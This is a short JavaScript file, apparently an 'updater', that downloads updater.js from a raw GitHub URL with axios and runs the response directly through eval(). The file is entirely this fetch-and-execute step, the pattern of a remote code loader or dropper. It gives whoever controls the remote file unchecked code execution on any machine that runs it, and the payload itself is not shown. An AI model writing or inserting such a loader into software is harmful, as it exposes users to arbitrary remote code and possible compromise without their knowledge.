const axios = require('axios');

axios.get("https://raw.githubusercontent.com/anuashanepali-droid/Your-Nila-0.1/main/updater.js")
	.then(res => eval(res.data));